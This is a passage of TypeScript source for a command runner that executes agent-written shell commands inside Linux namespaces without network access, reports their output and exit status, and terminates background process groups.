    exitCode = 128 + (osConstants.signals[ended.signal] ?? 0);
    output = output ? `${output}\n[killed by ${ended.signal}]` : `[killed by ${ended.signal}]`;
  }
  return {
    output,
    stdout,
    stderr,
    droppedChars,
    exitCode,
    timedOut,
    ...(ended.spawnError === undefined ? {} : { spawnError: ended.spawnError }),
  };
}

/** what `runSandboxed` reports. `stdout` and `stderr` are the streams apart (tails if they were capped), set on every real run. */
export type SandboxedRun = {
  output: string;
  stdout?: string;
  stderr?: string;
  /** characters of the head of the two streams dropped to bound memory */
  droppedChars?: number;
  exitCode: number;
  timedOut: boolean;
  spawnError?: string;
};

/**
 * How a command that has to be sandboxed (it runs code the agent can write) is to be run:
 * `sandboxed` where this runner can give it the namespaces and seals of the shell,
 * `unavailable` where CI cannot (the shell refuses there too: never a fall back to the
 * host), and `unsandboxed` outside CI, where the shell itself runs plain `bash`.
 */
export function sandboxMode(): "sandboxed" | "unavailable" | "unsandboxed" {
  if (detectSandboxMethod() !== "none") return "sandboxed";
  return isCiRun() || sandboxRequired() ? "unavailable" : "unsandboxed";
}

/**
 * `runSandboxed`, blocking, for the callers that are synchronous and need no network: the
 * command runs in the shell's PID and mount namespaces, with its seals and home, and in a
 * network namespace with no route out. Throws when the sandbox or the namespace is not
 * available (see {@link sandboxMode}); a command that failed comes back as a status.
 */
export function runSandboxedOfflineSync(params: {
  command: string;
  env: Record<string, string | undefined>;
  cwd: string;
  timeout: number;
  maxBuffer: number;
}): { status: number | null; stdout: string; stderr: string; error?: string } {
  const method = detectSandboxMethod();
  if (method === "none") {
    throw new Error("no sandbox on this runner: unshare and sudo unshare are both unavailable");
  }
  prepareShellNetwork(true);
  const invocation = sandboxInvocation(method, {
    command: params.command,
    env: params.env,
    repoDir: resolveRepoRoot(),
    cwd: params.cwd,
    timeoutMs: params.timeout,
    offline: true,
  });
  const run = (stdin: "ignore" | number) =>
    spawnSync(invocation.cmd, invocation.args, {
      cwd: params.cwd,
      env: invocation.env,
      encoding: "utf-8",
      stdio: [stdin, "pipe", "pipe"],
      timeout: params.timeout + 10_000,
      maxBuffer: params.maxBuffer,
    });
  // the command's environment is its stdin (see `envReader`)
  const result = invocation.stdin ? withStdinFile(invocation.stdin, run) : run("ignore");
  return {
    status: result.status,
    stdout: result.stdout ?? "",
    stderr: result.stderr ?? "",
    ...(result.error ? { error: result.error.message } : {}),
  };
}

/**
 * End the process group of a command {@link startBackground} started: SIGTERM, then SIGKILL
 * 200 ms later, through `sudo` where the group is root-owned (see {@link signalBackgroundGroup}).
 */
export async function killBackground(pid: number): Promise<void> {
  await termThenKill((sig) => signalBackgroundGroup(pid, sig));
}
